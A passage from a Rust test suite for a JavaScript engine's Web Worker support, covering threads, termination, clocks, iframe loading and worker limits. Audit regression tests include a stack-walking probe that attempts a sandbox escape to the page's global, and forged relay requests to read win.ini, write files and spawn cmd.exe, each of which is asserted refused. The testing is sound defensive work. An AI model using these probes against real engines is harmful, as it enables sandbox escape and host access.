    assert_eq!(unsafe { lfjs_bytecode_hits(w.js) }, 0);
    let w = World::trusted();
    assert_eq!(unsafe { lfjs_load_bytecode(w.js, envelope.as_ptr(), envelope.len()) }, LFJS_OK);
}

/// Pumps a world until `cond` (a script's expression) is true, or panics. Real time passes between pumps: a worker runs
/// on a thread of its own (workers.rs).
fn pump_until(w: &World, cond: &str) {
    let mut now = 1000.0;
    for _ in 0..1500 {
        if w.eval(cond) == "true" {
            return;
        }
        now += 10.0;
        w.call("__lily_pump", &format!("{now}"));
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    panic!("never: {cond}; console {:?}", w.host.console);
}

/// The workers alive under a test world's page (workers.rs).
fn live_workers(w: &World) -> usize {
    crate::world::World::of(w.js).map_or(0, |x| x.slot::<crate::ports::Ports>().hub.live_workers.load(std::sync::atomic::Ordering::SeqCst))
}

/// Waits (real time) until `cond` holds, or panics after `seconds`.
fn wait_for(seconds: u64, what: &str, mut cond: impl FnMut() -> bool) {
    let until = std::time::Instant::now() + std::time::Duration::from_secs(seconds);
    while !cond() {
        assert!(std::time::Instant::now() < until, "never: {what}");
        std::thread::sleep(std::time::Duration::from_millis(5));
    }
}

/// Workers on threads of their own (workers.rs): a worker that runs without end never holds the page's thread (the
/// page's pumps return at once), and `terminate()` stops it all the same (its engine interrupted from the page's
/// thread), its thread and its world ended.
#[test]
fn a_worker_runs_on_a_thread_of_its_own_and_terminate_stops_it_even_in_an_endless_loop() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        globalThis.wk = new Worker(URL.createObjectURL(new Blob([`onmessage = (e) => {
          if (e.data === 'spin') { postMessage('spinning'); for (;;) {} }
          postMessage('pong ' + e.data);
        };`])));
        wk.onmessage = (e) => got.push(e.data);
        wk.postMessage('a');"#,
    );
    pump_until(&w, "got.length === 1");
    assert_eq!(w.eval("got[0]"), "pong a");
    assert_eq!(live_workers(&w), 1);
    w.eval("wk.postMessage('spin')");
    pump_until(&w, "got.length === 2");
    // The worker spins on its own thread: the page goes on.
    let started = std::time::Instant::now();
    for i in 0..50 {
        w.call("__lily_pump", &format!("{}", 20_000 + i * 10));
    }
    assert!(started.elapsed() < std::time::Duration::from_millis(1000), "the page waited for its worker: {:?}", started.elapsed());
    assert_eq!(w.eval("1 + 1"), "2");
    w.eval("wk.terminate()");
    wait_for(5, "the spinning worker stopped", || live_workers(&w) == 0);
}

/// A worker in a loop that V8 does not stop (it unrolled it) is told to end: it takes no processor from then on, it counts no more among
/// its page's, its own workers end with it, and the page goes on, its next workers too. In a process of its own, where V8 unrolls loops.
#[test]
#[cfg(all(feature = "v8", unix))]
fn a_worker_that_nothing_stops_sleeps_once_it_is_told_to_end() {
    const HERE: &str = "LILYFRAME_TEST_ASLEEP";
    let Ok(here) = std::env::var(HERE) else {
        let run = |what: &str| {
            let name = concat!(module_path!(), "::a_worker_that_nothing_stops_sleeps_once_it_is_told_to_end").split_once("::").unwrap().1;
            let done = std::process::Command::new(std::env::current_exe().unwrap())
                .args([name, "--exact", "--nocapture", "--test-threads", "1"])
                .env(HERE, what)
                .env("LFJS_V8_FLAGS", "--turboshaft-loop-unrolling")
                .output()
                .unwrap();
            (done.status.code(), format!("{}{}", String::from_utf8_lossy(&done.stdout), String::from_utf8_lossy(&done.stderr)))
        };
        let (code, said) = run("each");
        assert!(code == Some(0) && said.contains("1 passed"), "{code:?} {said}");
        // (A page that goes on making them is ended, where its process is its host's to end: at the eighth here.)
        let (code, said) = run("many");
        assert!(code == Some(43) && said.contains("ended 3 8"), "{code:?} {said}");
        return;
    };
    unsafe extern "C" fn end(_: *mut c_void, why: c_int, amount: u64) {
        println!("ended {why} {amount}");
        unsafe { libc::_exit(40 + why) };
    }
    if here == "many" {
        unsafe { lfjs_set_last_resort(end, std::ptr::null_mut()) };
    }
    let processor = || {
        // SAFETY: a plain structure of numbers, which the system fills.
        let mut r: libc::rusage = unsafe { std::mem::zeroed() };
        unsafe { libc::getrusage(libc::RUSAGE_SELF, &mut r) };
        (r.ru_utime.tv_sec + r.ru_stime.tv_sec) as f64 + (r.ru_utime.tv_usec + r.ru_stime.tv_usec) as f64 / 1e6
    };
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("globalThis.got = []; globalThis.start = (code) => { const k = new Worker(URL.createObjectURL(new Blob([code]))); k.onmessage = (e) => got.push(e.data); return k; }; 0");
    let loops = [
        "for (;;) globalThis.last = new Array(1000)",
        "for (let i = 0; i < 1e13; i++) globalThis.last = new Array(1000)",
        "let n = 0; do { globalThis.last = new Array(300).fill(n) } while (++n)",
        "const make = Array.bind(null, 1000); for (;;) globalThis.last = make()",
        "const a = Array.from({ length: 1000 }, (_, i) => i); for (;;) a.sort((x, y) => y - x)",
        "const words = 'the quick brown frog jumps over the lazy pond'.split(' '); for (;;) globalThis.last = words.toSorted().concat(new Array(900))",
        // (A worker of its own, which goes on by itself.)
        "const own = new Worker('data:text/javascript,setInterval(() => {}, 5)'); setTimeout(() => { for (;;) globalThis.last = new Array(1000) }, 300)",
    ];
    let many: Vec<&str> = loops.iter().cycle().take(if here == "many" { 60 } else { loops.len() }).copied().collect();
    for code in many {
        w.eval("got.length = 0");
        w.eval(&format!("globalThis.wk = start({:?}); 0", format!("postMessage('spins'); {{ {code} }}")));
        pump_until(&w, "got.length === 1");
        // (Long enough for V8's last optimizer to have unrolled it.)
        let until = std::time::Instant::now() + std::time::Duration::from_millis(900);
        while std::time::Instant::now() < until {
            w.call("__lily_pump", "20000");
            std::thread::sleep(std::time::Duration::from_millis(5));
        }
        w.eval("wk.terminate()");
        wait_for(120, code, || live_workers(&w) == 0);
    }
    assert_eq!(here, "each", "sixty of them, and the page goes on");
    let asleep = crate::workers::ASLEEP.load(std::sync::atomic::Ordering::SeqCst);
    assert!(asleep >= 3, "{asleep} of {}: the others were stopped by V8", loops.len());
    let (before, began) = (processor(), std::time::Instant::now());
    std::thread::sleep(std::time::Duration::from_secs(1));
    let taken = processor() - before;
    assert!(taken < 0.1 * began.elapsed().as_secs_f64(), "{taken} s of a processor in {:?}", began.elapsed());
    // (Modules are shared by the process's isolates: one made by its bytes in the background, then at once.)
    w.eval("globalThis.made = 0; const bytes = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0, 1, 5, 1, 96, 0, 1, 127, 3, 2, 1, 0, 7, 5, 1, 1, 102, 0, 0, 10, 6, 1, 4, 0, 65, 42, 11]); WebAssembly.compile(bytes).then((m) => { made = new WebAssembly.Instance(new WebAssembly.Module(bytes)).exports.f() + new WebAssembly.Instance(m).exports.f(); })");
    pump_until(&w, "made === 84");
    // The page's own collections, and a worker that comes after.
    assert_eq!(w.eval("let held = []; for (let i = 0; i < 3000; i++) { held.push(new Array(2000).fill(i)); if (held.length > 50) held = []; } got.length = 0; start(\"postMessage('well')\"); 'made'"), "made");
    pump_until(&w, "got.length === 1");
    assert_eq!(w.eval("got[0]"), "well");
}

/// Time goes on while a worker's script runs, on performance.now() as on Date.now(): it stood still but for 5 µs a read,
/// so that a proof of work told to stop after 20 ms (a captcha's, in its worker) went on for 4,000 of its slices. And a
/// script that reads the clock without a pause does not put it ahead of the time.
#[test]
fn a_workers_clock_goes_on_while_its_script_runs() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        globalThis.wk = new Worker(URL.createObjectURL(new Blob([`
          const busy = (ms) => { const d = Date.now(); while (Date.now() - d < ms); };
          const probe = () => {
            const a = performance.now(); busy(60); const still = performance.now() - a;
            const b = performance.now(), d = Date.now(); while (Date.now() - d < 40) performance.now();
            postMessage([still, performance.now() - b - (Date.now() - d)]);
          };
          probe(); setTimeout(probe, 5);
        `])));
        wk.onmessage = (e) => got.push(e.data);"#,
    );
    pump_until(&w, "got.length === 2");
    for turn in ["got[0]", "got[1]"] {
        assert_eq!(w.eval(&format!("{turn}[0] >= 55 && {turn}[0] < 2000")), "true", "{}", w.eval(&format!("String({turn})")));
        assert_eq!(w.eval(&format!("Math.abs({turn}[1]) <= 3")), "true", "{}", w.eval(&format!("String({turn})")));
    }
    w.eval("wk.terminate()");
}

/// The same in an iframe's page shown on a screen, from its first script on.
#[test]
fn a_frames_clock_goes_on_from_its_first_script() {
    let w = World::granted("");
    w.call("__lily_load", r##"{"href":"http://site.test/index.html","frameScripts":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##);
    w.call("__lily_run", "");
    w.call("__lily_frame_step", "8.333");
    w.call("__lily_pump", "100");
    w.eval(
        r#"globalThis.got = [];
        const f = document.createElement('iframe');
        f.srcdoc = '<script>const a = performance.now(), d = Date.now(); while (Date.now() - d < 60); parent.got.push(performance.now() - a);</' + 'script>';
        document.body.append(f);"#,
    );
    for i in 0..40 {
        w.call("__lily_pump", &format!("{}", 110 + i * 10));
        if w.eval("got.length") == "1" {
            break;
        }
    }
    assert_eq!(w.eval("got[0] >= 55 && got[0] < 2000"), "true", "{}", w.eval("String(got)"));
}

/// The first animation frame asked for before the screen's step is said (a page's first script does), the others come on
/// the beats all the same, a step apart from the clock's start: its host tells them from a timer by that (scripts.rs,
/// `on_a_beat`). One a turn, those of a page that takes longer than a step too.
#[test]
fn animation_frames_come_on_the_beats_their_host_counts() {
    const STEP: f64 = 8.3333;
    let w = World::granted("");
    w.call("__lily_load", r##"{"href":"http://site.test/index.html","frameScripts":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##);
    w.eval("globalThis.n = 0; requestAnimationFrame(function f() { n++; requestAnimationFrame(f); })");
    w.call("__lily_run", "");
    w.call("__lily_frame_step", &STEP.to_string());
    let mut due: f64 = w.call("__lily_pump", "3").parse().unwrap();
    for turn in 1..=30 {
        let late = if turn % 3 == 0 { 21.0 } else { 0.001 };
        let now = due + late;
        due = w.call("__lily_pump", &format!("{now:.3}")).parse().unwrap();
        assert_eq!(w.eval("n"), turn.to_string());
        let beats = due / STEP;
        assert!((beats - beats.round()).abs() * STEP < 0.01, "turn {turn}: {due} is on no beat");
        assert!(due > now && due <= now + STEP * 1.5, "turn {turn}: {due} after {now}");
    }
}

/// Where a wheel may be refused, by the host's numbers: an element whose listener does not say it is passive, or says it is not;
/// everywhere once the window, the document or its root is told so in words (left unsaid there, they are passive).
#[test]
fn a_page_says_where_a_wheel_may_be_refused() {
    let w = World::granted("");
    w.call("__lily_load", r##"{"href":"http://site.test/index.html","frameScripts":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[{"i":3,"t":"div","a":{"id":"a"},"c":[]},{"i":4,"t":"div","a":{"id":"b"},"c":[]}]}]}]}}"##);
    let asked = || w.call("__lily_wheel_refusers", "");
    assert_eq!(asked(), "on");
    w.call("__lily_run", "");
    w.eval("a.addEventListener('wheel', () => {}, { passive: true }); b.addEventListener('scroll', () => {}); addEventListener('wheel', () => {}); document.addEventListener('wheel', () => {}); document.body.onwheel = () => {}");
    assert_eq!(asked(), "on");
    w.eval("b.addEventListener('wheel', () => {}); b.addEventListener('wheel', () => {}, { capture: true })");
    assert_eq!(asked(), "on 4");
    w.eval("a.addEventListener('mousewheel', () => {}, { passive: false })");
    assert_eq!(asked(), "on 4 3");
    w.eval("document.addEventListener('wheel', () => {}, { passive: false })");
    assert_eq!(asked(), "everywhere");
}

/// The same in a page from its first script on, and in an iframe it makes there, when its host says its clock is live
/// (`liveClock`): no screen's step is said before its first pump. A timer set at the end of a long script counts from
/// there: `setTimeout(f, 400)` in `load`, after 2.8 s of scripts, came 16 ms later (Chromium 152: 402). Unsaid (a capture),
/// the host's clock alone.
#[test]
fn a_pages_clock_goes_on_from_its_first_script_when_its_host_says_so() {
    for live in [true, false] {
        let w = World::granted("");
        let page = r##"{"href":"http://site.test/index.html","frameScripts":true,LIVE"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[{"i":3,"t":"script","a":{},"r":"SCRIPT"}]}]}]}}"##;
        let script = "globalThis.got = []; globalThis.busy = (ms) => { const a = performance.now(), d = Date.now(); while (Date.now() - d < ms); return performance.now() - a; }; \
            got.push(busy(60)); setTimeout(() => got.push('timer'), 50); \
            const f = document.createElement('iframe'); f.srcdoc = '<script>parent.got.push(parent.busy.call(null, 1) * 0 + (() => { const a = performance.now(), d = Date.now(); while (Date.now() - d < 60); return performance.now() - a; })())</' + 'script>'; document.body.append(f);";
        w.call("__lily_load", &page.replace("LIVE", if live { "\"liveClock\":true," } else { "" }).replace("SCRIPT", script));
        w.call("__lily_run", "");
        // (The host's clock at its first pump: what the scripts took.)
        w.call("__lily_pump", "62");
        assert_eq!(w.eval("got.includes('timer')"), (!live).to_string(), "live {live}: {}", w.eval("String(got)"));
        for i in 0..40 {
            w.call("__lily_pump", &format!("{}", 200 + i * 10));
        }
        let clocks = w.eval("got.filter((t) => t !== 'timer').map((t) => t >= 55 && t < 2000 ? 'goes on' : t < 1 ? 'stands' : t).join()");
        assert_eq!(clocks, if live { "goes on,goes on" } else { "stands,stands" }, "live {live}: {}", w.eval("String(got)"));
        assert_eq!(w.eval("got.includes('timer')"), "true");
    }
}

/// An iframe's `load` comes once its page has loaded, by the host's word, and the window's after it and after its pictures,
/// on the real time (`liveClock`): not for a lazy one, nor for one taken out, nor for ever for one the host does not
/// know. The window's came before all of them, an iframe's 1 ms after it was put in.
#[test]
fn a_windows_load_waits_for_its_iframes_and_its_pictures() {
    let page = r##"{"href":"http://site.test/index.html",HOLDS"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[{"i":3,"t":"script","a":{},"r":"SCRIPT"}]}]}]}}"##;
    let script = "globalThis.got = []; addEventListener('load', () => got.push('window ' + document.readyState)); \
        globalThis.add = (name, src, more = {}) => { const f = Object.assign(document.createElement('iframe'), more); f.onload = () => got.push(name); f.src = src; document.body.append(f); return f; }; \
        const p = new Image(); p.onload = p.onerror = () => got.push('picture'); p.src = 'missing.png'; ";
    let world = |holds: &str, more: &str, loads: Option<u8>| {
        let mut w = World::granted("");
        w.host.frame_loads = loads;
        w.call("__lily_load", &page.replace("HOLDS", holds).replace("SCRIPT", &format!("{script}{more}")));
        w.call("__lily_run", "");
        w
    };
    let turns = |w: &World, from: i32| {
        for i in 0..6 {
            w.call("__lily_pump", &format!("{}", from + i * 100));
        }
        w.eval("got.join()")
    };
    const HOLDS: &str = "\"liveClock\":true,";
    // Told so by its host, once it is.
    let mut w = world(HOLDS, "add('frame', 'http://other.test/')", Some(0));
    assert_eq!(turns(&w, 100), "picture");
    assert_eq!(w.eval("document.readyState"), "interactive");
    w.host.frame_loads = Some(1);
    assert_eq!(turns(&w, 1000), "picture,frame,window complete");
    // Its pictures alone hold it.
    assert_eq!(turns(&world(HOLDS, "", None), 100), "picture,window complete");
    // One whose address is taken away is awaited no more, and has no event.
    assert_eq!(turns(&world(HOLDS, "p.removeAttribute('src')", None), 100), "window complete");
    // A lazy one is not waited for, and has its event all the same once it has loaded.
    let mut w = world(HOLDS, "add('frame', 'http://other.test/', { loading: 'lazy' })", Some(0));
    assert_eq!(turns(&w, 100), "picture,window complete");
    w.host.frame_loads = Some(1);
    assert_eq!(turns(&w, 1000), "picture,window complete,frame");
    // One taken out is awaited no more, and has none.
    let w = world(HOLDS, "globalThis.f = add('frame', 'http://other.test/')", Some(0));
    assert_eq!(turns(&w, 100), "picture");
    w.eval("f.remove()");
    assert_eq!(turns(&w, 1000), "picture,window complete");
    // One the host never has in its page: for three seconds.
    let w = world(HOLDS, "add('frame', 'http://other.test/')", Some(2));
    assert_eq!(turns(&w, 100), "picture");
    std::thread::sleep(std::time::Duration::from_millis(3100));
    assert_eq!(turns(&w, 4000), "picture,frame,window complete");
    // Not held (a capture): as it was.
    let w = world("", "add('frame', 'http://other.test/')", Some(0));
    assert_eq!(w.eval("got.join()"), "window complete");
    assert_eq!(turns(&w, 100), "window complete,picture,frame");
}

/// C2-ter's probe (the audit of 2026-11-25: under quickjs-ng a worker run while the page called it reached the page's
/// global through Error.prepareStackTrace and CallSite.getFunction(), then spoke to the host as the page): a worker
/// looks at its own stack as its script starts, in its message handler, in a timer, and in a loop the page ends with
/// terminate(). On a thread and in a world of its own, every function there is its own: none whose constructor makes
/// another global, none of the page's. (And the probe sees functions: it is not blind.)
#[test]
fn no_function_of_the_page_is_ever_on_a_workers_stack() {
    let w = World::granted("capability fs\ncapability pty");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.fromWorker = [];
        const code = `
          function probe(where) {
            const kept = Error.prepareStackTrace;
            let sites = [];
            Error.prepareStackTrace = (e, s) => s;
            try { sites = new Error('probe').stack; } finally { Error.prepareStackTrace = kept; }
            let own = 0, foreign = 0, page = 0;
            for (const s of Array.isArray(sites) ? sites : []) {
              let f; try { f = s.getFunction(); } catch { f = undefined; }
              if (typeof f !== 'function') continue;
              let g = null; try { g = f.constructor('return globalThis')(); } catch { g = null; }
              if (g === globalThis) own++; else foreign++;
              if (g && g !== globalThis && (('document' in g) || ('lilyframe' in g))) page++;
            }
            console.log('probe ' + where + ': own ' + own + ' foreign ' + foreign + ' page ' + page);
          }
          probe('start');
          let ticks = 0;
          const timer = setInterval(function tick() { if (ticks++ < 3) probe('timer'); else clearInterval(timer); }, 1);
          onmessage = function handler(e) {
            probe('message');
            if (e.data === 'spin') { postMessage('spinning'); for (let i = 0; ; i++) if (i % 2000000 === 0 && i < 20000000) probe('spin'); }
          };`;
        globalThis.wk = new Worker(URL.createObjectURL(new Blob([code])));
        wk.onmessage = (e) => fromWorker.push(e.data);
        wk.postMessage('first');"#,
    );
    let probes = |w: &World| -> Vec<String> { w.host.asked.iter().filter(|(op, arg)| op == "console" && arg.contains("probe ")).map(|(_, arg)| arg.clone()).collect() };
    let has = |w: &World, what: &str| probes(w).iter().any(|p| p.contains(&format!("probe {what}:")));
    for t in 1..3000 {
        w.call("__lily_pump", &(10_000 + t * 10).to_string());
        if has(&w, "start") && has(&w, "message") && has(&w, "timer") {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    // The loop, ended by the page: probed while the page terminates it.
    w.eval("wk.postMessage('spin')");
    pump_until(&w, "fromWorker.length === 1");
    for t in 1..40 {
        w.call("__lily_pump", &(60_000 + t * 10).to_string());
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    w.eval("wk.terminate()");
    wait_for(5, "the worker ended", || live_workers(&w) == 0);
    for t in 1..20 {
        w.call("__lily_pump", &(70_000 + t * 10).to_string());
    }
    let all = probes(&w);
    for where_ in ["start", "message", "timer", "spin"] {
        assert!(has(&w, where_), "no probe at {where_}: {all:?}");
    }
    assert!(all.iter().all(|p| p.contains("foreign 0 page 0")), "a function of another global on a worker's stack: {all:?}");
    assert!(all.iter().any(|p| !p.contains("own 0 ")), "the probe saw no function at all: {all:?}");
}

/// The relay of a worker's requests (workers.rs) checks each as a worker's again, whatever the worker's own bridge did (a
/// worker's world is another engine on another thread: its own check is not this world's): a request put straight in
/// the queue for the host's files, programs, clipboard or opener never reaches the host, though the page was granted
/// them all; one for anything a worker has no use for is answered with nothing; its console goes through, the host
/// told a worker asks.
#[test]
fn a_request_forged_at_the_workers_relay_is_checked_again_as_a_workers() {
    let w = World::granted("capability fs\ncapability pty\ncapability clipboard-read\ncapability clipboard-write\ncapability open-external");
    w.call("__lily_load", PAGE);
    let bridge = crate::world::World::of(w.js).unwrap();
    let before = w.host.ops.len();
    for (op, arg, refused) in [
        ("fs.read", r#"{"path":"C:/Windows/win.ini"}"#, true),
        ("fs.write", r#"{"path":"C:/x","data":""}"#, true),
        ("pty.spawn", r#"{"file":"cmd.exe"}"#, true),
        ("clipboard.read", "", true),
        ("clipboard.write", "x", true),
        ("open", r#"{"url":"https://example.test/"}"#, true),
        ("navigate", r#"{"url":"https://example.test/"}"#, true),
        ("layout", "1", false),
        ("reflow", "[]", false),
        ("title", "\"forged\"", false),
        ("canvas", "1 1 1 AAAA", false),
        ("canvas.rgba", "1 1 1\n\u{0}\u{0}\u{0}\u{0}", false),
    ] {
        let (status, text) = crate::workers::serve_forged(bridge, w.js, op, arg);
        assert_eq!(status != 0, refused, "{op}: {status} {text}");
        assert!(!refused || text.contains("NotAllowedError") || text.contains("capability"), "{op}: {text}");
        assert!(w.host.ops[before..].iter().all(|o| o != op), "{op} reached the host: {:?}", &w.host.ops[before..]);
    }
    assert_eq!(w.host.ops.len(), before, "{:?}", &w.host.ops[before..]);
    // Its console goes through, as a worker's.
    crate::workers::serve_forged(bridge, w.js, "console", r#"["log","from the relay"]"#);
    assert_eq!(w.host.realms.last(), Some(&("console".to_string(), 2)));
    assert_eq!(unsafe { lfjs_calling_realm(w.js) }, 0, "after the relay: the host's own");
}

/// While the world serves a worker's request, the host can give it no bytecode (workers.rs): an envelope given then
/// would be the page's world's, and a marker answered to the worker a script it cannot run; the same host gives the
/// page its bytecode as before. (QuickJS's envelopes: V8 has none.)
#[cfg(not(feature = "v8"))]
#[test]
fn no_bytecode_is_given_to_the_pages_world_while_it_serves_a_worker() {
    let source = "var given = 6 * 7; String(given)";
    let envelope = compile(source, 0);
    let mut w = World::trusted();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // (The host's own bytecode for that source too, in its sealed cache: lfjs_cache_script.)
    assert_eq!(unsafe { lfjs_cache_script(w.js, source.as_ptr().cast(), source.len(), c"/lib.js".as_ptr(), 0) }, LFJS_OK, "{}", w.error());
    w.host.gives = Some((envelope, source.to_string()));
    // The page asks its host: the envelope is taken (0), and the host's own bytecode given (1).
    w.eval("console.log('from the page')");
    assert_eq!(w.host.given.last(), Some(&(0, LFJS_OK, 1)), "{:?}", w.host.given);
    // A worker asks (its console, served by the page's world): neither is given.
    w.host.given.clear();
    w.eval("new Worker(URL.createObjectURL(new Blob([\"console.log('from the worker')\"])));");
    for t in 1..2000 {
        w.call("__lily_pump", &(10_000 + t * 10).to_string());
        if w.host.given.iter().any(|g| g.0 == 2) {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    let from_worker: Vec<_> = w.host.given.iter().filter(|g| g.0 == 2).collect();
    assert!(!from_worker.is_empty(), "the worker's console never came: {:?}", w.host.given);
    assert!(from_worker.iter().all(|g| g.1 == -1 && g.2 == 0), "bytecode given while serving a worker: {from_worker:?}");
}

/// A page freed (`lfjs_free`) stops its workers and their own nested workers, even those that never yield, before it
/// returns (within the wait it allows them).
#[test]
fn a_page_freed_stops_its_workers_and_theirs() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.up = 0;
        const inner = `for (;;) {}`;
        const outer = `new Worker(URL.createObjectURL(new Blob([${JSON.stringify(inner)}]))); postMessage('up');`;
        const k = new Worker(URL.createObjectURL(new Blob([outer])));
        k.onmessage = () => up++;"#,
    );
    pump_until(&w, "up === 1");
    wait_for(5, "both workers alive", || live_workers(&w) == 2);
    let hub = crate::world::World::of(w.js).unwrap().slot::<crate::ports::Ports>().hub.clone();
    let started = std::time::Instant::now();
    drop(w);
    assert!(started.elapsed() < std::time::Duration::from_secs(4), "freeing the page waited {:?}", started.elapsed());
    wait_for(5, "every worker ended", || hub.live_workers.load(std::sync::atomic::Ordering::SeqCst) == 0);
}

/// At most MAX_WORKERS workers run under one page (each is a thread and an engine): one more is refused, with an error
/// event on its Worker, and the page goes on.
#[test]
fn a_page_runs_at_most_so_many_workers_and_the_next_one_is_refused() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let n = crate::workers::MAX_WORKERS + 2;
    w.eval(&format!(
        r#"globalThis.errs = 0; globalThis.keep = [];
        for (let i = 0; i < {n}; i++) {{
          const k = new Worker(URL.createObjectURL(new Blob(['onmessage = () => postMessage(1)'])));
          k.onerror = () => errs++;
          keep.push(k);
        }}"#
    ));
    pump_until(&w, "errs === 2");
    assert_eq!(live_workers(&w), crate::workers::MAX_WORKERS);
    w.eval("for (const k of keep) k.terminate()");
    wait_for(5, "the workers ended", || live_workers(&w) == 0);
}

// ---- The security audit of 2026-11-25 of the workers on threads: W4, W6, and what its surviving mutants asked of the
// tests (X2, X4, X6, X10, X13, X19). ----

/// The world's page as the bridge knows it, and the hub of its ports.
fn bridge_world(w: &World) -> (&'static crate::world::World, std::sync::Arc<crate::ports::Hub>) {
    let world = crate::world::World::of(w.js).expect("the bridge's world");
    (world, world.slot::<crate::ports::Ports>().hub.clone())
}

/// W4: a worker terminated before its scope started never adopts its end of its port: that end is closed, with what
/// its page posted there (1 MiB a round stayed in the hub: DataCloneError at the 64th): by the realm that handed it
/// when the Worker is terminated in the turn that makes it (no world was asked for), when its thread ends otherwise.
/// One refused past the bound leaves nothing either.
#[test]
fn a_worker_terminated_before_it_starts_leaves_nothing_waiting_for_it() {
    // (Room for the page and MAX_WORKERS of them: 64 MB were not enough where V8's pointers take eight bytes, and the
    // worker that passed them, stopped for good, took no message.)
    let w = World::with_memory(256 << 20);
    assert_eq!(unsafe { lfjs_set_capabilities(w.js, c"".as_ptr().cast(), 0) }, 0);
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let (world, hub) = bridge_world(&w);
    w.eval("globalThis.big = 'x'.repeat(1 << 20); globalThis.url = URL.createObjectURL(new Blob(['onmessage = () => {}']));");
    // Terminated in the turn that makes it.
    for round in 0..80 {
        let r = w.eval("(() => { const k = new Worker(url); try { k.postMessage(big); } catch (e) { return e.name + ' ' + e.message; } k.terminate(); return 'posted'; })()");
        assert_eq!(r, "posted", "round {round}");
    }
    w.call("__lily_pump", "1010");
    assert_eq!(hub.others_and_bytes(world.id), (0, 0));
    // Terminated a turn later: its world asked for, its thread started, its scope perhaps not.
    for round in 0..80 {
        let r = w.eval("(() => { globalThis.k = new Worker(url); try { k.postMessage(big); } catch (e) { return e.name + ' ' + e.message; } return 'posted'; })()");
        assert_eq!(r, "posted", "round {round}");
        w.call("__lily_pump", &format!("{}", 1020 + round * 10));
        w.eval("k.terminate()");
        wait_for(10, "the worker ended", || live_workers(&w) == 0);
    }
    wait_for(5, "nothing waits in the hub", || hub.others_and_bytes(world.id) == (0, 0));
    // Refused past the bound: its end closed at once, what is posted to it dropped.
    let n = crate::workers::MAX_WORKERS + 4;
    w.eval(&format!(
        "globalThis.keep = []; globalThis.errs = 0;
         for (let i = 0; i < {n}; i++) {{ const k = new Worker(url); k.onerror = () => errs++; k.postMessage(big); keep.push(k); }}"
    ));
    pump_until(&w, "errs === 4");
    // (Before any terminate(), which takes back a port too: what was posted to the refused ones is dropped already,
    // what was posted to the others taken by them. The second-pass audit's mutant Y3.)
    wait_for(5, "the refused workers' messages dropped", || hub.others_and_bytes(world.id).1 == 0);
    w.eval("for (const k of keep) k.terminate()");
    wait_for(10, "the workers ended", || live_workers(&w) == 0);
    wait_for(5, "nothing waits in the hub", || hub.others_and_bytes(world.id) == (0, 0));
}

/// The second-pass audit of worker-threads 03e9308, W11: in a worker, a script the host does not give (it answers
/// nothing: a file outside the site in FrogLight) is not an empty script: importScripts throws a NetworkError, a
/// nested Worker of that address fires error, as from the page.
#[test]
fn a_script_the_host_does_not_give_a_worker_is_not_an_empty_one() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        const body = "try { importScripts('file:///site/never-answered.js'); postMessage('imported'); } catch (e) { postMessage(e.name); }"
          + "const k = new Worker('file:///site/never-answered-either.js'); k.onerror = () => postMessage('nested error'); k.onmessage = () => postMessage('nested ran');";
        globalThis.k = new Worker(URL.createObjectURL(new Blob([body])));
        k.onmessage = (e) => got.push(e.data);"#,
    );
    pump_until(&w, "got.length === 2");
    assert_eq!(w.eval("got[0]"), "NetworkError");
    assert_eq!(w.eval("got[1]"), "nested error");
    w.eval("k.terminate()");
    wait_for(10, "the worker ended", || live_workers(&w) == 0);
}

/// W6: a worker is named by the realm that made it only, by an id no one guesses: another realm of the same world
/// (an iframe's) naming it stops and lowers nothing.
#[test]
fn a_worker_is_named_only_by_the_realm_that_made_it() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = [];
        globalThis.k = new Worker(URL.createObjectURL(new Blob(['onmessage = () => postMessage(String(isSecureContext))'])));
        k.onmessage = (e) => got.push(e.data);
        k.postMessage('?');"#,
    );
    pump_until(&w, "got.length === 1");
    let secure = w.eval("got[0]");
    assert_eq!(secure, w.eval("String(isSecureContext)"));
    let (world, _) = bridge_world(&w);
    let kids = crate::workers::children_of(world);
    assert_eq!(kids.len(), 1);
    let (id, realm) = kids[0];
    assert_eq!(realm, 0, "made by the page's realm");
    assert!(id > 1 << 16, "an id that counts the process's workers: {id}");
    for op in ["lily.worker.lower", "lily.worker.terminate"] {
        crate::workers::op(world, 5, op, &id.to_string()).unwrap();
        crate::workers::op(world, 0, op, &(id + 1).to_string()).unwrap();
    }
    std::thread::sleep(std::time::Duration::from_millis(300));
    assert_eq!(live_workers(&w), 1, "another realm stopped the page's worker");
    w.eval("k.postMessage('?')");
    pump_until(&w, "got.length === 2");
    assert_eq!(w.eval("got[1]"), secure, "another realm lowered the page's worker");
    crate::workers::op(world, 0, "lily.worker.terminate", &id.to_string()).unwrap();
    wait_for(5, "the worker ended, named by its own realm", || live_workers(&w) == 0);
}

/// What `lfjs_heap_stats` gives of a world, parsed.
